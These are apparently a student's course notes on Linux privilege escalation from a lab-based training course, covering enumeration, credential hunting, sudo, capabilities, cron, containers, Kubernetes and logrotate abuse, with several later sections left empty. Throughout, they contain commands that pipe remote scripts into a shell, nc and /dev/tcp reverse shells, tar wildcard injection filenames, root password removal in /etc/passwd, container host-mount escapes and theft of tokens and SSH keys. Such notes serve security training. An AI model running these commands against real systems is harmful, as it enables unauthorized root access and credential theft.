---
title: 'HTB Academy - Linux Privilege Escalation Course Notes'
excerpt: 'A simple study note written as I take "Linux Privilege Escalation" course in HackTheBox Academy'
date: '2025-09-26'
tags: ['cybersecurity', 'htb-academy', 'course-notes']
---

# Linux Privilege Escalation

## Introduction
Enumeration is the key to privilege escalation. Useful tool: [linPEAS](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS)
```sh
# Local network
sudo python3 -m http.server 80 #Host
curl 10.10.10.10/linpeas.sh | sh #Victim

# Without curl
sudo nc -q 5 -lvnp 80 < linpeas.sh #Host
cat < /dev/tcp/10.10.10.10/80 | sh #Victim

# Excute from memory and send output back to the host
nc -lvnp 9002 | tee linpeas.out #Host
curl 10.10.14.20:8000/linpeas.sh | sh | nc 10.10.14.20 9002 #Victim
```

Key details to check after gaining initial shell access:
- OS version: `cat /etc/os-release`
- Kernel version
- Running services: `ps aux | grep root`
- Installed packages and versions
- Logged in users
- User home directories: `ls /home`
	- SSH directory contents: `ls -l ~/.ssh`
	- Bash history: `history`
- Sudo privileges: `sudo -l`
- Configuration files: Commonly `.conf` or `.config` extension
- Readable shadow file
- Password hashes in `/etc/passwd`
- Cron jobs: `ls -la /etc/cron.daily`
- Unmounted file systems & additional drives: `lsblk`
- Writeable directories: `find / -path /proc -prune -o -type d -perm -o+w 2>/dev/null`
- Writeable files: `find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null`

## Information Gathering

### Environment Enumeration

| Command                                      | Usage                                                                        |
| -------------------------------------------- | ---------------------------------------------------------------------------- |
| `whoami`<br>`id`                             | User & group                                                                 |
| `hostname`                                   | Server name                                                                  |
| `ifconfig`<br>`ip a`                         | Subnet                                                                       |
| `sudo -l`                                    | Check sudo privilege                                                         |
| `cat /etc/os-release`                        | OS                                                                           |
| `echo $PATH`<br>`env \| grep path`           | PATH variable                                                                |
| `env`                                        | Environment variables                                                        |
| `uname -a`<br>`cat /proc/version`            | Kernel version                                                               |
| `lscpu`                                      | Host info (CPU architecture)                                                 |
| `cat /etc/shells`                            | Check login shells in server                                                 |
| `lsblk`                                      | Block devices on system (hard disk, USB, optical, etc.)                      |
| `lpstat`                                     | Check any printers attached to system                                        |
| `cat /etc/fstab`                             | Mounted & unmounted drives                                                   |
| `route`<br>`netstat -rn`                     | Routing table (Note: check `/etc/resolv.conf` if the host uses internal DNS) |
| `arp -a`                                     | ARP table. see what other hosts communicating with target                    |
| `cat /etc/passwd`                            | Existing users. Sometimes can see password hashes + what shells              |
| `cat /etc/group`                             | Check groups and assigned users to group. Can also use `getent group sudo`   |
| `df -h`                                      | Check mounted file systems                                                   |
| `cat /etc/fstab \| grep -v "#" \| column -t` | Check unmounted file systems (can only mount as root)                        |

To check in `/home`:
- `.bash_history`
- `.ssh/`: Can be used to achieve persistence/pivoting
- Config files (`*.conf` or `*.config`)
- Other sensitive files

Find hidden files & directories
```sh
find / -type f -name ".*" -exec ls -l {} \; 2>/dev/null | grep htb-student

find / -type d -name ".*" -ls 2>/dev/null
```
Default folders for temporary files:
- `/tmp`: Delete after 10 days, or at restart
- `/var/tmp`: Delete after 30 days
- `/dev/shm`

Check defenses:
- Exec shield
- iptables
- AppArmor
- SELinux
- Fail2ban
- Snort
- Uncomplicated firewall
Often we will not have the privileges to enumerate the configurations of these protections but knowing what, if any, are in place, can help us not to waste time on certain tasks.

### Linux Services & Internals Enumeration

| Command                                                                                                    | Usage                                                                                                         |
| ---------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------- |
| `ip a`                                                                                                     | Network interfaces                                                                                            |
| `cat /etc/hosts`                                                                                           |                                                                                                               |
| `lastlog`                                                                                                  | Each user's last login                                                                                        |
| `who` or `w`                                                                                               | Logged in users                                                                                               |
| `history`                                                                                                  | Command history                                                                                               |
| `find / -type f \( -name *_hist -o -name *_history \) -exec ls -l {} \; 2>/dev/null`                       | Find history files                                                                                            |
| `ls -la /etc/cron.daily/`                                                                                  | Cron daily. Can be leveraged when a misconfigured cron job runs                                               |
| `find /proc -name cmdline -exec cat {} \; 2>/dev/null \| tr " " "\n"`                                      | System processes, hardware, and other information (running processes, kernel parameters, system memory, etc.) |
| `apt list --installed \| tr "/" " " \| cut -d" " -f1,3 \| sed 's/[0-9]://g' \| tee -a installed_pkgs.list` | Installed packages                                                                                            |
| `sudo -V`                                                                                                  | Sudo version                                                                                                  |
| `ls -l /bin /usr/bin/ /usr/sbin/`                                                                          | Binaries                                                                                                      |
| `strace ping -c1 10.129.112.20`                                                                            | Track and analyze system calls and signal processing                                                          |
| `find / -type f \( -name *.conf -o -name *.config \) -exec ls -l {} \; 2>/dev/null`                        | Configuration files                                                                                           |
| `find / -type f -name "*.sh" 2>/dev/null \| grep -v "src\|snap\|share"`                                    | Scripts                                                                                                       |
| `ps aux \| grep root`                                                                                      | Running services by certain user                                                                              |

Compare existing binaries with [GTFObins](https://gtfobins.github.io/)
```sh
for i in $(curl -s https://gtfobins.github.io/ | html2text | cut -d" " -f1 | sed '/^[[:space:]]*$/d');do if grep -q "$i" installed_pkgs.list;then echo "Check GTFO for: $i";fi;done
```

### Credential Hunting

The `/var` directory typically contains the web root for whatever web server is running on the host. The web root may contain database credentials or other types of credentials that can be leveraged to further access. 

The spool or mail directories, if accessible, may also contain valuable information or even credentials. It is common to find credentials stored in files in the web root (i.e. MySQL connection strings, WordPress configuration files).

| Command                                                           | Usage                                                                    |
| ----------------------------------------------------------------- | ------------------------------------------------------------------------ |
| `find / ! -path "*/proc/*" -iname "*config*" -type f 2>/dev/null` | Find credentials stored in files in the web root (with `config` in name) |
| `ls ~/.ssh`                                                       | SSH Keys                                                                 |
| `cat ~/.ssh/known_hosts`                                          | List of public keys for all the hosts which the user has connected to    |

## Environment-based Privilege Escalation

### Path Abuse
PATH: Environment variable that specifies the set of directories where an executable can be located, allowing a user to type a command without specifying the absolute path

Adding `.` to a user's PATH adds their current working directory to the list. we could replace a common binary such as `ls` with a malicious script such as a reverse shell.
```sh
PATH=.:$PATH
export PATH
```
Example: just typing `ls` will call the malicious script named `ls` in the current working directory instead of the binary located at `/bin/ls`

### Wildcard Abuse

| **Character** | **Significance**                                                                                                                                      |
| ------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------- |
| `*`           | An asterisk that can match any number of characters in a file name.                                                                                   |
| `?`           | Matches a single character.                                                                                                                           |
| `[ ]`         | Brackets enclose characters and can match any single one at the defined position.                                                                     |
| `~`           | A tilde at the beginning expands to the name of the user home directory or can have another username appended to refer to that user's home directory. |
| `-`           | A hyphen within brackets will denote a range of characters.                                                                                           |

Example: `tar` command have `--checkpoint-action=ACTION` to run action on each checkpoint. 

```
mh dom mon dow command
*/01 * * * * cd /home/htb-student && tar -zcf /home/htb-student/backup.tar.gz *
```

As this cron uses `*`, it can be used to unintendedly gives flag to `tar command`.

```sh
echo "" > "--checkpoint-action=exec=sh root.sh"
echo "" > --checkpoint=1

ls -la
```

### Escaping Restricted Shells

Restricted shells example: `rbash`, `rksh`, `rzsh`

#### Command Injection
```sh
ls -l `pwd` 
```
Would cause the `ls` command to be executed with the argument `-l`, followed by the output of the `pwd` command

#### Command Substitution.
If the shell allows users to execute commands by enclosing them in backticks, it may be possible to escape by executing a command in a backtick substitution.

#### Command Chaining
Use multiple commands in a single command line with `;` or `|`

#### Environment variables
Modifying or creating environment variables that the shell uses to execute commands that are not restricted by the shell. 

If the shell uses an env to specify the directory in which commands are executed, it may be possible to escape from the shell by modifying the value to specify a different directory

#### Shell functions
Define and call shell functions that execute commands not restricted by the shell if the shell allows users to define and call shell functions.

Trick! [source](https://exploit-notes.hdks.org/exploit/network/protocol/restricted-shell-bypass/)
- `echo /bin/*`: List files in a directory
- `while read line; do echo $line; done < flag.txt`: Read file content

## Permissions-based Privilege Escalation

### Special Permissions

Set User ID upon Execution (`setuid`) permission can allow a user to execute a program or script with the permissions of another user, typically with elevated privileges. The `setuid` bit appears as an `s`

```sh
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null
```

Many programs have additional features that can be leveraged to execute commands and, if the `setuid` bit is set on them, these can be used for our purpose.

The Set-Group-ID (`setgid`) permission is another special permission that allows us to run binaries as if we were part of the group that created them.

```sh
find / -uid 0 -perm -6000 -type f 2>/dev/null
```

Important: [GTFOBins](https://gtfobins.github.io/)

### Sudo Rights Abuse

Check if user has sudo privilege: `sudo -l`. Rights entries with the `NOPASSWD` option can be seen without entering a password

Misconfigs:
- Granted root-level permission without requiring password
- Permitted command specified too losely, allowing users to run in unintended way

Example for `(ALL) NOPASSWD: /usr/sbin/tcpdump`
```sh
man tcpdump
# -z postrotate-command

echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.3 443 >/tmp/f' > /tmp/.test

sudo tcpdump -ln -i eth0 -w /dev/null -W 1 -G 1 -z /tmp/.test -Z root
```
By specifying the `-z` flag, an attacker could use `tcpdump` to execute a shell script.

[AppArmor](https://wiki.ubuntu.com/AppArmor) in more recent distributions has predefined the commands used with the `postrotate-command`, effectively preventing command execution.

> [!note]
> Best practices for sudo rights:
> - Always specify the absolute path. Otherwise, an attacker may be able to leverage PATH abuse
> - Grant `sudo` rights sparingly and based on the principle of least privilege

### Privileged Groups

- LXD
  Ubuntu's container manager. Membership of this group can be used to escalate privileges by creating an LXD container, making it privileged, and then accessing the host file system at `/mnt/root`. Consult this [post](https://www.digitalocean.com/community/tutorials/how-to-set-up-and-use-lxd-on-ubuntu-16-04) for more information.
- Docker
  Can spawn new docker containers. Can create new docker instance, like to root with `docker run -v /root:/mnt -it ubuntu`
- Disk
  Have full access to any devices contained within `/dev`, including `/dev/sda1` which is main device used by OS. An attacker with these privileges can use `debugfs` to access the entire file system with root level privileges
- ADM
  Read all logs stored in `/var/log`. Could be leveraged to gather sensitive data stored in log files

### Capabilities

Allows specific privileges to be granted to processes.

Vulnerability:
- Grant privileges to processes that are not adequately sandboxed or isolated from other processes
- Misuse or overuse of capabilities

When capabilities are set, the binary will be able to perform specific actions that it would not be able to perform without the capabilities
```sh
sudo setcap cap_net_bind_service=+ep /usr/bin/vim.basic
```

| **Capability**         | **Description**                                                                                                                                           |
| ---------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `cap_sys_admin`        | Allows to perform actions with administrative privileges, such as modifying system files or changing system settings.                                     |
| `cap_sys_chroot`       | Allows to change the root directory for the current process, allowing it to access files and directories that would otherwise be inaccessible.            |
| `cap_sys_ptrace`       | Allows to attach to and debug other processes, potentially allowing it to gain access to sensitive information or modify the behavior of other processes. |
| `cap_sys_nice`         | Allows to raise or lower the priority of processes, potentially allowing it to gain access to resources that would otherwise be restricted.               |
| `cap_sys_time`         | Allows to modify the system clock, potentially allowing it to manipulate timestamps or cause other processes to behave in unexpected ways.                |
| `cap_sys_resource`     | Allows to modify system resource limits, such as the maximum number of open file descriptors or the maximum amount of memory that can be allocated.       |
| `cap_sys_module`       | Allows to load and unload kernel modules, potentially allowing it to modify the operating system's behavior or gain access to sensitive information.      |
| `cap_net_bind_service` | Allows to bind to network ports, potentially allowing it to gain access to sensitive information or perform unauthorized actions.                         |

Values for `setcap` command

| **Capability Values** | **Description**                                                                                                                                                                                                                                                                                                                                                                                                               |
| --------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `=`                   | Sets the specified capability for the executable, but does not grant any privileges                                                                                                                                                                                                                                                                                                                                           |
| `+ep`                 | This value grants the effective and permitted privileges for the specified capability to the executable. This allows the executable to perform the actions that the capability allows but does not allow it to perform any actions that are not allowed by the capability.                                                                                                                                                    |
| `+ei`                 | This value grants sufficient and inheritable privileges for the specified capability to the executable. This allows the executable to perform the actions that the capability allows and child processes spawned by the executable to inherit the capability and perform the same actions.                                                                                                                                    |
| `+p`                  | This value grants the permitted privileges for the specified capability to the executable. This allows the executable to perform the actions that the capability allows but does not allow it to perform any actions that are not allowed by the capability. This can be useful if we want to grant the capability to the executable but prevent it from inheriting the capability or allowing child processes to inherit it. |

Capabilities to escalate to root

|**Capability**|**Description**|
|---|---|
|`cap_setuid`|Allows a process to set its effective user ID, which can be used to gain the privileges of another user, including the `root` user.|
|`cap_setgid`|Allows to set its effective group ID, which can be used to gain the privileges of another group, including the `root` group.|
|`cap_sys_admin`|This capability provides a broad range of administrative privileges, including the ability to perform many actions reserved for the `root` user, such as modifying system settings and mounting and unmounting file systems.|
|`cap_dac_override`|Allows bypassing of file read, write, and execute permission checks.|

Enumerate capabilities
```sh
find /usr/bin /usr/sbin /usr/local/bin /usr/local/sbin -type f -exec getcap {} \;
```

Exploit
```sh
getcap /usr/bin/vim.basic
# /usr/bin/vim.basic cap_dac_override=eip
# it can escalate the privileges of the user who runs it

echo -e ':%s/^root:[^:]*:/root::/\nwq!' | /usr/bin/vim.basic -es /etc/passwd
cat /etc/passwd | head -n1
```

## Service-based Privilege Escalation

### Vulnerable Services

Example: [Screen](https://linux.die.net/man/1/screen) 4.5.0 suffers from a privilege escalation vulnerability due to a lack of a permissions check when opening a log file. Then use the exploit script.

### Cron Job Abuse

The `crontab` command can create a cron file, which will be run by the cron daemon on the schedule specified. When created, the cron file will be created in `/var/spool/cron` for the specific user that creates it.

Certain applications create cron files in the `/etc/cron.d` directory and may be misconfigured to allow a non-root user to edit them, like running script that is writeable and runs as root.

We can confirm that a cron job is running using [pspy](https://github.com/DominicBreuker/pspy), a command-line tool used to view running processes without the need for root privileges. We can use it to see commands run by other users, cron jobs, etc. It works by scanning [procfs](https://en.wikipedia.org/wiki/Procfs).
```sh
./pspy64 -pf -i 1000
```

> [!important]
> If editing a script, make sure to `ALWAYS` take a copy of the script and/or create a backup of it

### LXD (Linux Daemon)

Containers share an operating system and isolate application processes from the rest of the system. Usage example:
- Facilitate monitoring to find errors in the system that often have nothing to do with newly developed applications
- Isolation of processes that usually require root privileges

Linux Containers (`LXC`) is an operating system-level virtualization technique that allows multiple Linux systems to run in isolation from each other on a single host by owning their own processes but sharing the host system kernel for them. Linux Daemon ([LXD](https://github.com/lxc/lxd)) is similar in some respects but is designed to contain a complete operating system.

Ways to exploit:
- Create our container and transfer it to the target system
- Use an existing container
Such templates often do not have passwords, especially if they are uncomplicated test environments.

```sh
# Import container as an image
lxc image import ubuntu-template.tar.xz --alias ubuntutemp
lxc image list

# Configure security.privileged flag and the root path for the container
# disables all isolation features, allowing to act on host
lxc init ubuntutemp privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true # mount / into /mnt/root

# Start container & login
lxc start privesc
lxc exec privesc /bin/bash # we are root now
```

### Docker

2 primary components:
- Docker daemon/server: running container, interact, and managing container on host system
- Docker client: where we issue command, communicate with daemon.

Ways:
- Shared directories: Specific directory/files on host system can be made accessible within container. Directories can be mounted as read-only or read-write, depending on administrator requirements.
- Docker Sockets: Special file that allows us and processes to communicate with the Docker daemon
- Docker Group
- Docker Socket: If writeable (`/var/run/docker.sock`), we can use to escalate privilege
#### Shared directories
When we get access to the docker container and enumerate it locally, we might find additional (non-standard) directories on the docker’s filesystem.

Example:
```
root@container:~$ cd /hostsystem/home/cry0l1t3
root@container:/hostsystem/home/cry0l1t3$ ls -l
root@container:/hostsystem/home/cry0l1t3$ cat .ssh/id_rsa
```
From here, we can copy `id_rsa` file and use it.

#### Docker Sockets

Allows us and process to communicate with docker daemon. Access to the Docker socket is typically restricted to specific users or user groups, ensuring that only trusted individuals can issue commands and interact with the Docker daemon. By exposing the Docker socket over a network interface, we can remotely manage Docker hosts, issue commands, and control containers and other resources.

We can create our own Docker container that maps the host’s root directory (`/`) to the `/hostsystem` directory on the container. With this, we will get full access to the host system.

```sh
# inside container
/tmp/docker -H unix:///app/docker.sock run --rm -d --privileged -v /:/hostsystem main_app
/tmp/docker -H unix:///app/docker.sock ps

/tmp/docker -H unix:///app/docker.sock exec -it 7ae3bcc818af /bin/bash # gain root

cat /hostsystem/root/.ssh/id_rsa
```

#### Docker Group

To gain root privileges through Docker, the user we are logged in with must be in the `docker` group. Alternatively, Docker may have SUID set, or we are in the Sudoers file, which permits us to run `docker` as root.

#### Writeable Docker Socket 

Usually in `/var/run/docker.sock`. If we act as a user, not in one of these two groups, and the Docker socket still has the privileges to be writable, then we can still use this case to escalate our privileges.

```sh
docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it ubuntu chroot /mnt bash # gain root
```

### Kubernetes

Kubernetes is a container orchestration system, which functions by running all applications in containers isolated from the host system through `multiple layers of protection`. Kubernetes revolves around the concept of pods, which can hold one or more closely connected containers. Each pod functions as a separate virtual machine on a node, complete with its own IP, hostname, and other details.

K8's API server interaction `curl https://10.129.10.11:6443 -k
`
Extracting pods: `https://10.129.10.11:10250/pods -k`
or `kubeletctl -i --server 10.129.10.11 pods`

Check available commands: `kubeletctl -i --server 10.129.10.11 scan rce`

Executing commands: `kubeletctl -i --server 10.129.10.11 exec "id" -p nginx -c nginx`

PrivEsc:
- Extract token: `kubeletctl -i --server 10.129.10.11 exec "cat /var/run/secrets/kubernetes.io/serviceaccount/token" -p nginx -c nginx | tee -a k8.token`
- Extract cert: `kubeletctl --server 10.129.10.11 exec "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt" -p nginx -c nginx | tee -a ca.crt`
- List privilege: `export token="cat k8.token" && kubectl --token=$token --certificate-authority=ca.crt --server=https://10.129.10.11:6443 auth can-i --list`
- Create new pod: `kubectl --token=$token --certificate-authority=ca.crt --server=https://10.129.96.98:6443 apply -f privesc.yaml && kubectl --token=$token --certificate-authority=ca.crt --server=https://10.129.96.98:6443 get pods` 
- Extract root SSH key: `kubeletctl --server 10.129.10.11 exec "cat /root/root/.ssh/id_rsa" -p privesc -c privesc`

### Logrotate

`logrotate` takes care of archiving or disposing of old logs. Has many features, including specification of:
- size
- age
- action if size/age factor reached

Configuration file: `cat /etc/logrotate.conf`
Force new rotation: set the date after the individual log files in `sudo cat /var/lib/logrotate.status`
Find corresponding configuration files: `ls /etc/logrotate.d/*`

To exploit logrotate:
1. Have write permissions
2. logrotate run as root
3. vulnerable versions: 3.8.6, 3.11.0, 3.15.0, 3.18.0
Prefabricated exploit: https://github.com/whotwagner/logrotten

```sh
git clone https://github.com/whotwagner/logrotten.git
cd logrotten
gcc logrotten.c -o logrotten

# craft payload
echo 'bash -i >& /dev/tcp/10.10.14.2/9001 0>&1' > payload

# determine which option logrotate uses
grep "create\|compress" /etc/logrotate.conf | grep -v "#"

./logrotten -p ./payload /tmp/tmp.log
```

### Misc. Techniques



## Linux Internals-based Privilege Escalation

### Kernel Exploits



### Shared Libraries



### Shared Object Hijacking



### Python Library Hijacking



## Recent 0-Days

### Sudo



### Polkit



### Dirty Pipe



### Netfilter



## Linux Hardening
